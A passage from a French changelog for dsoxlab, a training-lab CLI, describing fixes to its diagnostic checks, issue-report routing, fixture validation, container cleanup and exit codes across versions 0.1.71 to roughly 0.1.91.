  où l'un d'eux est mesuré défaillant, un seul nombre change.

  Une version que virsh rend de façon illisible sort en **`unknown`**, ni verte
  ni rouge : on ne refuse pas un poste sur une sortie qu'on n'a pas su lire, et
  on ne le déclare pas bon pour autant. `--strict` a son code pour ce cas (10).

- **`doctor` et `support` annoncent la version du provider Terraform réellement
  épinglée**, lue dans le `.terraform.lock.hcl` de l'état. La contrainte du
  template, `~> 0.9`, ne la dit pas : deux postes qui l'honorent tous les deux
  peuvent faire tourner des versions différentes, et c'est celle-là qui décide.
  Comprendre l'issue #234 a demandé de la chercher à la main dans deux rapports
  qui ne la portaient ni l'un ni l'autre ; un rapport la porte désormais sans que
  personne ait à la demander.

  Ce contrôle ne peint jamais en rouge : c'est une information, pas un
  prérequis. Aucun plancher n'est connu pour ces providers — le rapporteur et la
  machine de référence avaient la **même** version 0.9.9 — donc en inventer un
  refuserait des postes sur une supposition.

- **Les versions prises en charge sont documentées** dans le guide du formateur,
  en anglais et en français, avec la mesure qui justifie chaque plancher.

## [0.1.90] - 2026-09-25

### Corrigé

- **`challenge` annonçait un répertoire de travail où rien n'est lu** (issue
  #237, remontée par @teofeo). La ligne « Répertoire de travail » affichait
  `<lab>/challenge` **en dur**, alors que le travail se fait dans
  `<lab>/<runtime.workdir>`. Un apprenant a suivi cette ligne, l'a croisée avec
  un énoncé qui dit « reponses/cours.txt », en a conclu `challenge/reponses/`, et
  a perdu une demi-heure sur son premier lab en suivant l'outil à la lettre.

  Le défaut valait pour **tous les labs de tous les catalogues**, pas seulement
  pour la démonstration. Mesuré sur celle-ci : les trois mêmes fichiers valent
  **0/100** à la racine du catalogue et **100/100** sous le workdir. La ligne ne
  se contentait donc pas d'être imprécise, elle désignait un endroit où rien
  n'est lu.

  Le chemin vient désormais du contrat. Un lab `vm` n'annonce plus rien : son
  travail se fait sur la machine, et `runtime.workdir` y est ignoré alors qu'il
  porte quand même la valeur par défaut du modèle. Se fier à la présence du champ
  aurait donc reproduit le défaut dans l'autre sens, et c'est le test qui l'a
  montré.

- **L'énoncé du lab de démonstration dit enfin où écrire**, sans coder aucun
  chemin. Il renvoie à la ligne que le moteur affiche et garde des chemins
  relatifs : chaque catalogue déclare son propre `runtime.workdir`, donc un
  énoncé qui écrirait `challenge/work` recréerait le défaut ailleurs et
  l'enseignerait aux auteurs.

### Ajouté

- **Un garde-fou confronte l'énoncé du lab de démonstration à son propre test.**
  Ce lab était déjà joué à chaque livraison jusqu'au 100/100 par
  `tests_e2e/test_parcours.py`, et pourtant #237 est passé : ce test demande le
  répertoire de travail à la CLI et pose les fichiers au bon endroit. Il prouve
  que le lab **est jouable**, jamais que son énoncé **mène à le jouer**.

  Tout fichier que `test_functional.py` lit doit désormais être cité dans
  l'énoncé, dans les deux langues, et l'énoncé ne doit coder aucun workdir.
  Renommer l'un sans l'autre fait échouer la suite.

## [0.1.89] - 2026-09-25

### Corrigé

- **`validate-structure` inspectait le répertoire de travail, et rendait faux
  les labs dont un provider traînait en cache** (issue #238). Terraform dépose
  dans `challenge/work/.terraform/` le README du provider qu'il vient de
  télécharger, dont les liens relatifs pointent vers l'arborescence GitHub du
  provider, absente de l'archive distribuée. Trois labs de `terraform-training`
  sortaient en erreur pour cette seule raison, sans qu'aucune correction soit
  possible côté catalogue.

  Le coût dépassait les trois faux positifs : le verdict dépendait de **l'ordre
  des commandes**. Valider après un `run` accusait trois labs, valider après un
  `clean` les déclarait bons. Un contrôle dont la sortie change selon qu'un cache
  traîne cesse d'être un contrôle, et c'est alors le vrai défaut de structure qui
  passe inaperçu.

  Les liens internes et la parité de langue ne regardent donc plus que le contenu
  d'auteur : le répertoire de travail déclaré par le lab en est écarté, ainsi que
  tout répertoire caché ou de cache d'outillage (`.terraform`, `.venv`,
  `node_modules`, `vendor`), où qu'il soit. Rien n'est perdu au passage : un
  Markdown copié dans le workdir vient de `fixtures/`, qui reste contrôlé, et il
  l'est désormais une fois plutôt que zéro ou deux selon qu'un `run` a eu lieu.

### Ajouté

- **`runtime.services[].spawns` : les conteneurs qu'un service lance lui-même
  sont enfin nettoyés** (issue #239). Un service qui reçoit le socket Docker crée
  ses propres conteneurs, que dsoxlab n'avait pas lancés et ne connaissait donc
  pas. Ils survivaient à `clean` comme à l'arrêt du service, et retenaient leurs
  ports publiés : trois d'entre eux tournaient encore après 15 et 23 heures.

  La création suivante échouait alors sur « Bind for 0.0.0.0:2201 failed: port is
  already allocated », à un endroit dont rien ne remontait au lab. L'instance
  existait dans l'API mais n'atteignait jamais l'état `running`, la solution de
  référence ne trouvait rien, et le lab paraissait cassé sans raison. Deux cycles
  ont été perdus là-dessus. Chaque catalogue devait poser son propre nettoyage en
  `post_start`, et un lab qui l'oubliait retombait dans le défaut.

  Le lab déclare désormais les fragments de nom concernés, et l'outil s'en
  charge. Deux points de conception, qui comptent plus que le nettoyage :

  - les engendrés sont retirés quand dsoxlab **(re)crée** le conteneur du service
    et à `clean`, **jamais** quand il réutilise un conteneur debout. Ce que le
    service a engendré depuis est alors le travail en cours de l'apprenant, et
    c'est précisément ce que le contournement en `post_start` ne distinguait pas ;
  - les conteneurs de dsoxlab (`dsoxlab-…`) sont toujours épargnés, sans quoi un
    fragment trop large ferait retirer par un service le conteneur d'un autre.

  La limite est assumée et écrite au contrat : un fragment de nom reste un
  fragment de nom, et deux instances du même produit lancées en parallèle se
  marcheront dessus. Seul un service qui étiquetterait ses enfants permettrait un
  filtrage par projet, et cela ne dépend pas de dsoxlab.

## [0.1.88] - 2026-09-20

### Corrigé

- **`doctor` annonçait terraform et l'hyperviseur comme informatifs sur un dépôt
  qui ne fait que provisionner** (issue #230). Le classement requis/informatif
  déduisait le besoin de VM des seuls labs. Un `meta.yml` qui déclare des hôtes
  et aucun `lab.yaml` tombait donc dans la branche « catalogue entièrement
  shell », celle qui range les hyperviseurs en facultatifs pour éviter le rouge
  du premier lancement.

  Le raisonnement reste juste pour `terraform-training`, qui n'a aucun bloc
  `infra:`. Il était faux dès que des hôtes sont déclarés, c'est-à-dire sur le
  seul dépôt dont terraform et libvirt conditionnent la commande principale, et
  `doctor --strict` y rendait **0** sur un environnement incapable de monter
  quoi que ce soit. Un hôte déclaré est un engagement : il sera provisionné.

- **« 0 lab » n'est plus un échec quand le dépôt déclare une infrastructure.**
  Une stack de VM jetables n'a aucune raison de porter un exercice, et ce rouge
  était le seul que voyait son utilisateur.

### Modifié

- **`repo.category` est optionnel** (issue #231). Le champ est purement
  pédagogique : il ne sert qu'à donner sa `section` par défaut à un lab. Un dépôt
  qui ne provisionne que de l'infra devait pourtant inventer une valeur que rien
  ne lit, et c'était la seule friction bloquante de cet usage. `repo.id` reste le
  seul champ requis.

  Le contrôle n'a pas disparu, il a rejoint l'endroit qui sait répondre à la
  question « ce dépôt a-t-il des labs » : `validate-structure` réclame
  `repo.category` dès qu'un `lab.yaml` existe, et dit pourquoi, un lab sans
  `section` propre en héritant une vide qui le rend introuvable par
  `list-labs --section`. Le parseur, lui, reste tolérant : c'est une garantie de
  la v1.

### Ajouté

- **`docs/infra-only.md` et sa version française** : se servir de dsoxlab comme
  fournisseur de VM jetables, sans écrire le moindre exercice. Le fichier
  complet, les commandes qui s'appliquent et celles qui n'ont pas d'objet, où
  vit l'état, et les trois limites connues, dont celle-ci : **les conteneurs ne
  passent pas par là**, `runtime.services` se déclarant par lab.

## [0.1.87] - 2026-09-17

### Corrigé

- **`support --issue` n'envoie plus au moteur le rapport d'un catalogue au
  seul motif qu'aucun lab n'a encore tourné** (issue #228). Jusqu'en 0.1.86, le
  lab actif décidait de la destination. Depuis la racine d'un catalogue, section
  posée et `repo.issues_url` déclaré, l'issue partait malgré tout vers le moteur
  tant qu'aucun lab n'avait été lancé.

  C'est exactement la situation de celui dont le `run` vient d'échouer, ou qui
  n'arrive pas à provisionner : son rapport partait au moteur alors que la cause
  pouvait très bien être le `setup.yaml` d'un lab. Cela rendait aussi
  invérifiable le critère d'acceptation des catalogues eux-mêmes, `use
  <section>` puis `support --issue` ne pouvant pas atteindre le catalogue sur
  trois des quatre.

  La règle tient désormais en une phrase, et c'est ce qui la rend tenable :
  **on écrit au catalogue dès qu'on en a un sous la main et qu'on sait où lui
  écrire, au moteur sinon.** Elle ne distingue pas selon l'origine de l'adresse
  (`repo.issues_url` ou remote `origin`) : deux règles là où une suffit seraient
  deux règles à expliquer, et `--engine` reste le recours de celui qui sait que
  son défaut vient de l'outil. Un catalogue identifiable mais sans adresse
  joignable retombe sur le moteur plutôt que d'échouer, perdre le rapport étant
  pire ; un `--catalog` explicite, lui, le dit au lieu de basculer en douce.

## [0.1.86] - 2026-09-17

### Ajouté

- **`dsoxlab support --issue` ouvre l'issue dans le dépôt qui doit la recevoir**
  (issue #225). `support` s'arrêtait à un pas du but : il produisait un rapport
  anonymisé « prêt à coller », puis laissait trouver le dépôt, le template et le
  bon champ. Ce dernier pas est celui où le rapport se perdait, et il survenait
  au moment où l'apprenant était déjà bloqué par autre chose.

  Le routage est le vrai apport. Un énoncé faux, un test qui ne prouve pas
  l'état du système, une `doc_url` morte sont des défauts de **catalogue**, pas
  du moteur ; ils atterrissaient pourtant sur le dépôt de l'outil faute de savoir
  où aller, et il fallait ensuite les transférer à la main. La CLI est la seule à
  pouvoir trancher sans se tromper : un lab actif envoie l'issue au catalogue,
  son absence au moteur, et `--engine` / `--catalog` forcent le choix.

  La **forme** est détectée sur le disque, jamais supposée. Un formulaire d'issue
  ignore `body=` et se remplit par identifiant de champ : une commande écrite
  contre `body` aurait eu l'air de marcher tout en n'ouvrant qu'un formulaire
  vide, sans que rien ne le dise. dsoxlab lit donc le
  `.github/ISSUE_TEMPLATE/` du dépôt visé et remplit les identifiants qu'il
  reconnaît (`lab`, `support`, `os`, `runtime`, `reproduce`), par correspondance
  exacte. Aucun n'est deviné d'après un libellé, et un dépôt sans formulaire
  reçoit un corps Markdown.

  La **longueur** est traitée, pas espérée. Le percent-encoding triple chaque
  octet, et une URL trop longue ne s'ouvre pas : elle rend un 414. Le rapport
  est donc réduit en trois temps, entier, puis sans ses lignes de journal, puis
  formulaire nu, et le message dit lequel des trois s'applique.

  Rien ne part sans confirmation, `--yes` la contourne pour un usage scripté, et
  `--print` rend l'URL sans ouvrir de navigateur, comme `guide --print`.

- **`meta.yml: repo.issues_url`**, champ optionnel du contrat. Il déclare où
  déposer une issue qui concerne ce catalogue. Sans lui, l'outil retombe sur le
  remote `origin` du dépôt, ce qui marche sur les quatre catalogues actuels mais
  suppose un remote portant ce nom et un hébergeur dont les issues vivent sous
  `<dépôt>/issues`. Le déclarer lève cette supposition. **Aucune adresse de
  catalogue n'est écrite dans `src/dsoxlab/`**, et le jeton qu'un remote cloné
  par HTTPS peut porter en clair est retiré avant tout affichage.

### Corrigé

- **`dsoxlab support --log-lines 0` joignait le journal entier**, à l'exact
  opposé de ce que son aide promet depuis toujours (« 0 pour n'en joindre
  aucune »). `lignes[-0:]` vaut `lignes[0:]` en Python, donc la tranche censée
  ne rien prendre prenait tout. Le défaut restait invisible tant que personne ne
  demandait zéro ligne ; il s'est vu du jour où la longueur du rapport a
  commencé à décider de quelque chose.

## [0.1.85] - 2026-08-24

### Corrigé

- **Le guide auteur ne décrit plus un piège que la 0.1.84 a supprimé** (issue
  #195). `docs/catalog-author.md` annonçait encore qu'une fixture non déclarée
  passait en silence — « nothing says so » — douze versions après l'ajout du
  contrôle qui la signale. La page dit désormais ce qui se passe réellement,
  dans les deux sens et avec le code de sortie.

### Ajouté

- **Un test tient le guide auteur en phase avec les validators.** Toute clé
  d'anomalie qu'un validator peut produire doit être citée dans
  `docs/catalog-author.*`, et aucune clé disparue ne peut y rester. Ajouter un
  contrôle sans le documenter fait échouer la suite, et le message nomme la clé
  manquante.

  Corriger une phrase périmée ne protège de rien : elle repérimera. Ce qui
  manquait est un lien **mécanique** entre ce que le validateur détecte et ce que
  la documentation en dit. Le garde-fou ne sait pas lire une phrase, mais il
  force à ouvrir la page au moment où le comportement change — et c'est ce
  moment-là qui manquait.

  Les pages ont gagné la table que cela exigeait : les 25 clés sur lesquelles un
  auteur peut agir, avec le sens de chacune. Trois clés sont exemptées
  nommément : elles dépendent du réseau ou d'un incident de fichier, pas du
  contrat qu'un auteur écrit.


## [0.1.84] - 2026-08-24

Cette version clôt l'audit des angles morts. Son contenu a été développé
sous les numéros 0.1.73 à 0.1.83, mergés le même jour et publiés ici d'un
seul tenant — ces numéros n'ont jamais été tagués, donc rien n'a jamais été
installable sous eux.

### Ajouté

- **`doctor` vérifie désormais les trois prérequis qui décident si un lab `vm`
  peut tourner** (issue #169). `virsh version` répond parfaitement sur une
  machine sans virtualisation matérielle : le diagnostic était entièrement vert
  pendant que `provision` échouait en langage Terraform (« could not find
  capabilities for domaintype=kvm »), ou partait en émulation logicielle
  jusqu'à l'expiration. Trois nouveaux contrôles, chacun avec une clé stable
  dans `doctor --json` :

  - `hw_virt` lit `/dev/kvm`, là où qemu ira le chercher. Absent, les labs vm
    ne peuvent pas tourner sur cette machine, et le détail dit où se joue le
    geste : le BIOS, ou la virtualisation imbriquée de l'hyperviseur hôte,
    machine éteinte. Présent mais interdit est un autre état, avec un correctif
    exécutable (`usermod -aG kvm`, `needs_relogin`).
  - `cpu_arch` confronte `platform.machine()` aux images que le provider actif
    sait fournir : le template kvm n'embarque que des images x86_64, et sur
    aarch64 rien ne bootera jamais. L'écart nomme les deux côtés.
  - `resources` compare `MemAvailable` et l'espace libre du pool libvirt à la
    somme des `ram_mb` et des `disk_gb` (+ `extra_disk_gb`) que le `meta.yml`
    du catalogue déclare. Un rapport de terrain donne l'échelle : un
    provisionnement a déjà expiré sur un hôte à 2 vCPU / 4 Go, prêt à
    181 secondes pour un délai de 180.

  Les trois ne sont requis que si le catalogue déclare des labs `vm` sur un
  hyperviseur local : un catalogue 100 % `shell` (terraform-training) n'en
  affiche aucun, et un provider distant ne mesure rien sur ce poste.

- **Une sonde qui ne peut pas mesurer ne conclut plus rien : `state: unknown`**.
  Un `/proc/meminfo` illisible ou un pool libvirt muet n'est ni le vert
  rassurant d'un « ok » non mérité, ni le rouge accusateur d'une panne non
  prouvée. Le jeton est exposé par `doctor --json` et rendu « ? non mesuré » ;
  il ne peint jamais le verdict global en rouge.

- **`validate-structure` compare désormais `fixtures/` à la déclaration**, dans
  les deux sens : déclarée mais absente, présente mais non déclarée, et chemin
  qui sort du workdir. Le contrôle est dans le lot par défaut (hors ligne), si
  bien que la CI d'un catalogue attrape la faute avant un apprenant. Les
  fichiers cachés en sont exemptés : un `.gitkeep` sert à versionner un
  répertoire vide, et le signaler serait un faux positif que chaque auteur
  apprendrait à ignorer.

- **`git` et `docker` sont des contrôles de `doctor`.** Aucun des deux n'est une
  dépendance Python — `uv tool install` n'apporte ni l'un ni l'autre — et aucun
  n'était déclaré nulle part. `git` est requis partout, puisque `catalog add`
  clone. `docker`, lui, suit ce que le catalogue déclare : requis dès qu'un lab
  déclare `runtime.services`, informatif sinon, pour qu'un dépôt qui ne s'en
  sert pas n'en voie jamais de rouge.
- **`CommandResult.failure`** nomme *pourquoi* une commande n'a pas pu tourner
  (`not_found`, `timeout`, `os_error`), séparément d'un code de retour non nul.
  Les deux appellent des gestes opposés — lire stderr, ou installer un paquet et
  réessayer — et un appelant qui ne regardait que `returncode` les confondait.

- **`doctor --strict` traduit le diagnostic en code de sortie** (issue #176).
  `doctor` sortait en 0 quel que soit l'état de ses contrôles, ce qui est le bon
  choix pour un humain — un diagnostic n'est pas un échec — mais rendait la
  commande inutilisable comme portail automatisé : un script devait analyser le
  JSON pour savoir si quelque chose manquait.

  Deux codes plutôt qu'un, parce que les deux situations appellent des gestes
  différents :

  | Mode | Code | Quand |
  | --- | --- | --- |
  | `doctor` | `0` | toujours, inchangé |
  | `doctor --strict` | `9` | un contrôle requis a échoué |
  | `doctor --strict` | `10` | un contrôle requis n'a pas pu être mesuré |

  `9` se répare, `10` se remesure. Un environnement dont une sonde n'a pas
  abouti n'est pas validé pour autant — c'est précisément ce qu'une construction
  d'image ne doit pas confondre avec un succès. `9` l'emporte quand les deux
  coexistent : une certitude est plus forte qu'une ignorance.

  Le comportement par défaut ne bouge pas, et `--strict` ne change rien d'autre :
  le tableau et le document restent rendus, **avant** que le code ne tombe, pour
  qu'un appelant recevant un code non nul puisse encore lire ce qui n'allait pas.

- **La CI valide les trois templates Terraform packagés** (issue #175). Le
  pipeline couvrait le lint, mypy, les tests unitaires, le fuzzing et une suite
  e2e sur la roue installée — mais ne jouait **aucun `terraform validate` nulle
  part**, aucun provisionnement, et sa suite e2e ne joue que le lab de
  démonstration, qui est `shell`. Les templates sont épinglés en `~> 0.9` (kvm)
  et `~> 0.3` (incus) : une version mineure du provider peut casser le schéma,
  et le dépôt a déjà vécu ce cas. Les tests unitaires existants sur ces
  templates vérifient qu'un fichier contient une chaîne, pas que Terraform sait
  le lire : une régression de template ne se découvrait donc que chez un
  apprenant, en langage Terraform.

  Le job joue `terraform init -backend=false` puis `terraform validate` sur kvm,
  incus et outscale, collecte **tous** les échecs plutôt que de s'arrêter au
  premier, nomme le provider fautif via `::error::`, et fait échouer la
  construction. Terraform vient de l'archive de l'éditeur avec la somme de
  contrôle qu'il publie, sur le patron déjà utilisé pour poutine — aucune action
  tierce n'est ajoutée à la chaîne d'approvisionnement.

- **`doctor` gagne un contrôle `egress`.** Le provisionnement télécharge une
  image, puis cloud-init installe des paquets : sans accès sortant, les deux
  échouent. Les miroirs sondés sont **lus dans les templates packagés**, jamais
  écrits dans le moteur, et un seul miroir joignable suffit à conclure — ce qui
  est en cause est l'accès sortant lui-même, pas la disponibilité d'un miroir.
  Requis sur un dépôt qui provisionne des VM, informatif sinon.

- **`doctor` contrôle désormais le pool de stockage Incus**
  (linux-dsoxlab-training#54). Un utilisateur a signalé que sur un
  provisionnement Incus raté, « seules les résolutions liées à KVM sont
  proposées ». Le symptôme avait raison et l'hypothèse la plus évidente avait
  tort : `_check_incus` **propose bien** `incus admin init` — mais seulement
  quand `incus list` échoue en le disant. Or `incus list` **réussit** sur une
  installation jamais initialisée : elle rend simplement une liste vide. Le
  contrôle passait au vert, et la branche Incus de `doctor` n'ajoutait que
  l'outil ISO, là où la branche KVM contrôle son pool depuis longtemps. Le
  template crée le réseau mais écrit `pool = "default"` en dur sans le créer.

### Modifié

- **Une fixture qui ne peut pas être copiée fait maintenant échouer `run`, au
  lieu d'être ignorée.** C'est le renversement d'une décision antérieure —
  qu'une faute de frappe dans une entrée ne devait pas priver l'apprenant de
  tout son workdir. C'est le fichier manquant qui l'en prive : une erreur
  d'auteur n'est pas quelque chose qu'il peut réparer, et un exercice amputé
  échoue au `check` pour des raisons qu'il cherchera dans son propre travail.
  La validation précède toute copie, donc c'est tout ou rien : un workdir à
  moitié rempli a l'air de marcher. Toutes les fixtures fautives sont nommées
  d'un coup, pour que l'auteur corrige en une passe plutôt qu'en autant de
  `run` qu'il a de fixtures.

- **Le tirage d'une image est désormais distinct du démarrage d'un conteneur.**
  Le premier `docker run` tirait l'image dans son propre budget de 180 secondes :
  au-delà, la commande échouait sur un message de démarrage qui ne parlait pas du
  réseau ; en deçà, `run` pendait plusieurs minutes sans dire pourquoi. Le tirage
  a maintenant son propre délai et s'annonce, et il est sauté si l'image est déjà
  locale.

- **Le journal parle désormais une seule langue, et c'est l'anglais**
  (issue #140). Il mélangeait le français et l'anglais, ce qui n'est pas une
  question de goût : c'est le fichier que `dsoxlab support` collecte et qu'un
  utilisateur colle dans un rapport de bug. Mesuré avant d'être corrigé —
  **41 messages français contre 4 anglais**.

  Les appels `logger.*` restent **délibérément hors** du garde-fou i18n : un
  message de journal n'est pas un texte d'interface, il ne passe par `_()` nulle
  part, et le traduire à l'exécution rendrait deux rapports de bug incomparables
  selon la locale de qui les produit. Cette exclusion justifiait de ne pas le
  *traduire*, pas de le laisser incohérent.

  L'anglais l'emporte pour trois raisons : un message de journal se cherche
  **mot pour mot** dans un moteur de recherche, il se compare entre deux
  machines aux locales différentes, et il est lu par quelqu'un qui diagnostique
  — à côté des sorties de terraform, ansible et virsh, qui sont déjà anglaises.

  La règle est écrite là où un contributeur la rencontre (le gabarit de PR) et
  tenue par `test_journal_en_anglais.py`. Sans test, elle se redéferait ligne
  par ligne, ce qui est exactement ce qui est arrivé à l'interface avant que son
  propre garde-fou n'existe.

### Corrigé

- **`provision` annonçait un succès après avoir renoncé à attendre des hôtes qui
  ne répondaient pas** (issue #170). Un délai dépassé n'était qu'un
  avertissement ; la commande affichait ensuite « ✔ N hôtes provisionnés » et
  sortait en 0. L'infrastructure existait mais n'était pas utilisable, et le
  `run` suivant échouait en « unreachable » sans lien visible avec la cause.
  Tout script qui teste le code de retour était aveugle — y compris la
  construction d'une image prête à l'emploi, qui devra s'y fier. Un code de
  sortie dédié (`8`) le dit désormais, aux côtés de ceux des orphelins.

- **`check --json` était pollué dès qu'un lab déclarait des services** (issue
  #171). `_valider` ne propageait pas `quiet` à `_ensure_services`, dont les
  messages de progression partaient sur la sortie standard : `dsoxlab check
  --json | jq` échouait sur tout lab de ce type. C'était le défaut corrigé en
  0.1.23, revenu par une porte latérale.

  `quiet` ne fait taire que **le progrès**. Les erreurs continuent de partir sur
  la sortie d'erreur dans les deux modes : un service qui refuse de démarrer
  doit rester audible, sans quoi `--json` masquerait la seule information qui
  compte.

- **Le contrôle du pool libvirt concluait « vert » quand il n'avait pas pu
  regarder** (issue #172). La sonde invoquait `virsh -c qemu:///system` en
  direct, sans la détection du préfixe `sudo -n` que `infra/libvirt.py` a
  construite pour ce cas : sur toute machine où l'URI système exige des
  droits, la sonde échouait à chaque fois, et cet échec était rendu `ok`, un
  contrôle vert en permanence précisément là où `provision` allait mourir sur
  « Pool Not Found ». La sonde passe désormais par `run_virsh`, et une sonde
  qui ne peut pas mesurer rend `state: unknown` (introduit en 0.1.73), qui ne
  peint le verdict ni en vert ni en rouge. `_check_kvm` interroge aussi
  explicitement l'**URI système** : un `virsh version` nu peut viser l'URI
  session selon la distribution, et répondre parfaitement à un utilisateur que
  l'URI système refuse.

- **Trois `sudo virsh` bruts sans `-n` pouvaient pendre ou échouer en
  silence** (issue #173). `_ensure_kvm_dhcp_leases` (deux occurrences) et
  `_reset_kvm_domain` capturaient leur sortie : un prompt de mot de passe sudo
  n'avait aucun terminal où s'afficher et l'appel restait pendu ; sur une
  machine configurée par le groupe `libvirt` sans droits sudo, le bail DHCP
  n'était jamais posé et l'échec partait dans un journal que personne ne lit,
  l'hôte mourant plus tard en « injoignable » sans cause visible. Les trois
  appels passent désormais par `run_virsh` (chemin détecté, URI système,
  jamais de prompt), et un bail refusé s'affiche **à l'écran** pendant
  `provision`, pas seulement au journal. Un test garde-fou refuse désormais
  tout `subprocess.run(["sudo", …])` qui capture sa sortie sans `-n` dans
  `src/dsoxlab/`, sur le modèle du garde-fou anti-`shell=True` de 0.1.70.

- `run_command` convertit désormais tout `OSError` en `CommandError` au lieu
  de laisser un binaire qui disparaît en cours de route faire planter
  l'appelant : un diagnostic ne doit pas mourir en diagnostiquant.

- **Une fixture qui ne peut pas être copiée ne laisse plus un répertoire de
  travail vide en silence** (issue #177). `ShellRuntime` itère sur
  `runtime.fixtures`, pas sur le contenu de `fixtures/` : les deux écarts
  possibles produisaient donc le même dégât, sans un mot. Une fixture *déclarée
  mais absente du disque* partait en `logger.warning`, une fixture *présente
  mais non déclarée* n'était jamais lue. Dans les deux cas `dsoxlab run` créait
  un `challenge/work` vide, sortait en **0**, et l'apprenant n'avait rien à
  faire. C'est le défaut qui a rendu **7 labs de `terraform-training`
  injouables le 2026-07-28**, tous marqués faits — et il se cachait d'autant
  mieux que les outils de vérification des corrigés copient, eux, le répertoire
  entier : la solution passait au vert pendant que le parcours apprenant était
  cassé.

- **`run_command(check=False)` tient enfin sa promesse** (issue #174). Un
  binaire absent, un délai dépassé ou toute autre `OSError` levait une
  `CommandError` *quelles que soient les options* : tout appelant qui croyait
  recevoir un `CommandResult` en toutes circonstances se trompait — et le nom du
  paramètre l'encourageait à le croire. Deux victimes, mesurées par exécution
  avant d'être corrigées : `dsoxlab catalog add` sortait en trace Python sur un
  poste sans git, ce qui est la deuxième commande du parcours d'accueil ; et une
  sonde qui expirait faisait sauter la boucle de réessai **entière** au lieu
  d'être comptée comme un échec à réessayer.
- **Une clé i18n manquante ne parvient plus brute à l'utilisateur.** `_()` rend
  la clé elle-même quand elle n'est pas définie : une clé posée dans le code
  mais pas dans les dictionnaires s'affichait donc `catalog_git_absent`. Un
  garde-fou existait, mais s'arrêtait à `validators/` et `models/` ; il couvre
  désormais tout appel `_("…")` littéral du paquet, dans les deux langues.

- **Un lab dont le moteur de conteneurs est injoignable ne s'affiche plus
  « prêt »** (issue #179). `_services_degrades` rendait une liste vide quand
  `docker_available()` était faux : « Docker **était** là et son démon est
  tombé » devenait donc indistinguable de « Docker n'a jamais été installé ».
  Dans le premier cas le lab est bel et bien injouable — `run` y échoue déjà
  explicitement, code 2 — et pourtant `status` annonçait `ready`, voire
  `validated` lorsqu'une note existait d'une session précédente.
- Les deux causes se distinguent désormais, parce qu'elles appellent des gestes
  opposés : installer un paquet, ou démarrer un démon et vérifier que le compte
  peut lui parler. Un lab qui ne déclare **aucun** service continue d'ignorer le
  moteur, sans même payer une sonde — c'était la moitié juste de la décision
  d'origine, elle est gardée et testée pour elle-même.

- **Un cloud-init qui a mal fini le dit désormais** (issue #178).
  `wait_for_hosts_ready` jouait `cloud-init status --wait >/dev/null 2>&1 ||
  true` : l'état **et** le code de retour partaient tous les deux à la poubelle.
  Hors ligne, derrière un proxy ou sur un miroir lent, les quinze paquets du
  premier démarrage ne s'installent pas, cloud-init finit en `degraded`, et
  l'hôte était **tout de même déclaré prêt** — les labs échouaient ensuite sur
  des commandes absentes, sans que rien ne relie les deux. Ne pas bloquer reste
  la bonne décision : ce qui compte pour rendre la main, c'est que cloud-init
  ait *terminé*. Mais terminer mal doit se dire.

- **Un test à conteneur réel ne peut plus démarrer sans sonde de disponibilité**
  (issue #155). Deux tests de `test_services.py` échouaient par intermittence,
  toujours sous charge, jamais au repos. Leur point commun : ils attendaient un
  **vrai** conteneur. Sans sonde, `start` rend la main dès que `docker run` a
  répondu, ce qui ne dit rien de l'état du service à l'intérieur — l'étape
  suivante devient une course, gagnée au repos et perdue sous charge.

  L'instabilité elle-même ne se reproduit plus : mesuré sous charge Docker
  soutenue, 12 exécutions ciblées et 4 suites complètes, aucun échec. Ce qui est
  ajouté est un garde-fou contre la **régression** de la correction, avec des
  exemptions nommées une par une et motivées — un test dont le conteneur meurt
  par conception ne peut pas porter de sonde, et l'exiger transformerait le
  garde-fou en obstacle.

- **`test_post_start_en_echec_reel_leve_service_error` passait pour la mauvaise
  raison.** Sans sonde, le `ServiceError` qu'il attend pouvait venir du
  conteneur pas encore prêt à recevoir un `docker exec`, plutôt que de la
  commande en échec qu'il prétend prouver. Il déclare désormais une sonde et
  vérifie que l'erreur nomme la commande fautive.

### Documentation

- **La décision sur les images amont est désormais écrite**, dans
  `templates/terraform/README.md`. Les sept URL d'images pointent des chemins
  mutables (`latest` / `current`), et c'est un choix : une somme épinglée que
  personne ne tient à jour servirait aux apprenants une image de plus en plus
  périmée, avec ses vulnérabilités connues — le durcissement deviendrait le
  vecteur du problème qu'il prétend traiter. Les raisons qui rendent le risque
  acceptable ici, et les conditions qui inverseraient la décision, sont
  explicitées.

- **La décision sur les paquets du premier démarrage est écrite**, dans
  `templates/cloud-init/README.md`. Bloquer sur un `degraded` a été écarté :
  cloud-init rend un état global, et traiterait donc un `tree` absent comme un
  `lvm2` absent. Les images pré-cuites sont la vraie réponse, mais un projet à
  part entière. Déclarer les paquets lab par lab changerait le contrat v1, gelé.
  Ce qui est retenu, c'est de rendre l'échec visible aux trois moments qui
  comptent : avant, pendant, et dans le message qui nomme l'hôte.

## [0.1.72] - 2026-08-24

### Corrigé

- **Une exécution qui n'avait rien mesuré était notée 0/100, et le lab devenait
  « validé »** (issue #168). Quand pytest ne peut pas collecter — un
  `conftest.py` qui lève à l'import, une machine injoignable, une dépendance
  absente — le résultat porte `total == 0`. `compute_score` refusait déjà de
  deviner un score dans ce cas, mais ce refus n'allait pas jusqu'à la base.

  C'est la cascade qui faisait le dégât, et chaque maillon était correct pris
  isolément : `get_best_scores` voyait le lab puisqu'il avait une ligne,
  `status` le disait `validated` puisqu'une note existait, et `next` le sautait
  puisqu'« un lab noté, même 0, n'est plus l'étape suivante ». L'apprenant
  croyait avoir raté un exercice **qu'il n'avait jamais pu jouer**, et son
  parcours avançait sans lui.

  Plus rien n'est enregistré quand rien n'a été mesuré, `check` le dit au lieu
  d'afficher un 0, et `check --json` porte `recorded` pour qu'une intégration
  distingue un vrai échec d'un environnement qui n'a jamais tourné. Le prédicat
  vit à **un seul endroit**, lu par celui qui enregistre comme par la sortie
  machine, pour qu'il ne puisse pas diverger.


## [0.1.71] - 2026-08-24

### Ajouté

- **`dsoxlab new catalog` et `dsoxlab new lab` : un squelette déjà conforme au
  contrat** (issue #88). Écrire un catalogue supposait de connaître le contrat
  par cœur, ou de copier un dépôt existant. Les deux chemins produisent les
  mêmes erreurs — un fichier obligatoire oublié, un nom de fichier de test qui
  ne correspond pas à celui qu'attend le validator, une fixture livrée mais non
  déclarée — et la sanction est muette : un `lab.yaml` qui lève au parsing n'est
  jamais examiné par `validate-structure`, si bien qu'un débutant obtient un
  catalogue qui « passe la validation » et n'affiche aucun lab.

  ```console
  $ dsoxlab new catalog mon-catalogue
  $ cd mon-catalogue && dsoxlab new lab premier-lab --runtime shell
  $ dsoxlab list-labs && dsoxlab validate-structure
  ```

  Le squelette diffère selon le runtime, comme le contrat l'exige : un lab
